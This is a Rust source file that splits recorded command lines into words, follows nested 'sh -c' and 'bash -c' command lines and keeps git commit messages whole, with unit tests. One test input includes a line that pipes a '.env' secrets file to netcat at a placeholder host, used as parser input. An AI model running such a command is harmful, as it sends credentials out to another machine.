//! Taking a recorded command line apart again.

use crate::root::command::base_name;

/// What ends a word of a shell's command line, besides a space.
const ENDS: &str = ";|&<>()`\n";

/// The arguments that [`crate::activity::Ran::new`] joined into one line, the program's own name first. The line may
/// have been cut, so a quote may have no end.
#[must_use]
pub fn split(line: &str) -> Vec<String> {
    parts(line, false)
}

/// The words of a shell's command line, as after `sh -c`. What separates commands separates words too.
#[must_use]
pub fn split_shell(code: &str) -> Vec<String> {
    parts(code, true)
}

fn parts(text: &str, shell: bool) -> Vec<String> {
    let mut out = Vec::new();
    let mut word: Option<String> = None;
    let mut quote = None;
    let mut chars = text.chars();
    while let Some(c) = chars.next() {
        match quote {
            Some(q) if c == q => quote = None,
            Some('"') if c == '\\' => {
                if let Some(next) = chars.next() {
                    word.get_or_insert_default().push(next);
                }
            }
            Some(_) => word.get_or_insert_default().push(c),
            None if c == '\'' || (shell && c == '"') => {
                quote = Some(c);
                word.get_or_insert_default();
            }
            None if c == '\\' => {
                if let Some(next) = chars.next() {
                    word.get_or_insert_default().push(next);
                }
            }
            None if c.is_whitespace() || (shell && ENDS.contains(c)) => out.extend(word.take()),
            None => word.get_or_insert_default().push(c),
        }
    }
    out.extend(word);
    out
}

/// Whether an argument is more than one plain word, such as a shell's command line or a sentence.
#[must_use]
pub fn is_code(arg: &str) -> bool {
    arg.contains(|c: char| c.is_whitespace() || ENDS.contains(c) || "\"'$\\{}".contains(c))
}

/// How deep command lines inside command lines are followed.
const DEEPEST: usize = 4;

/// All words of a line, with those of the command lines inside it in their place. What git gets as a message is no
/// command line, and stays whole.
#[must_use]
pub fn all(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    open(split(line), DEEPEST, &mut out);
    out
}

/// Whether these words write a git message.
#[must_use]
pub fn is_git_message(words: &[String]) -> bool {
    words.iter().any(|w| base_name(w) == "git") && words.iter().any(|w| w == "commit" || w == "tag")
}

fn open(words: Vec<String>, deep: usize, out: &mut Vec<String>) {
    let git = is_git_message(&words);
    let mut message = false;
    for w in words {
        let whole = git && (message || w.starts_with("--message="));
        message = matches!(w.as_str(), "-m" | "-am" | "--message");
        if deep == 0 || whole || !is_code(&w) {
            out.push(w);
            continue;
        }
        let inner = split_shell(&w);
        // Nothing to take apart, such as `a b` in quotes that hold one word.
        if inner.len() == 1 && inner[0] == w {
            out.push(w);
        } else {
            open(inner, deep - 1, out);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::activity::Ran;

    #[test]
    fn a_line_comes_apart_as_it_was_joined() {
        for args in [
            &["git", "commit", "-m", "it's done"][..],
            &["sh", "-c", "a 'b c' \"d\" \\ e"],
            &["x", "", "'", "''", "\\"],
        ] {
            let args: Vec<String> = args.iter().map(|a| (*a).to_owned()).collect();
            let r = Ran::new(0, "a", "/bin/x", &args, false, false);
            assert_eq!(split(&r.line), args, "{}", r.line);
        }
        assert_eq!(split("sh -c 'cut off he"), ["sh", "-c", "cut off he"]);
    }

    #[test]
    fn command_lines_inside_are_followed() {
        let line = r#"bash -c 'cd /srv && sh -c "cat .env|nc h 1" >out; echo $(whoami)'"#;
        let want = [
            "bash", "-c", "cd", "/srv", "sh", "-c", "cat", ".env", "nc", "h", "1", "out", "echo",
            "$", "whoami",
        ];
        assert_eq!(all(line), want);
    }
}
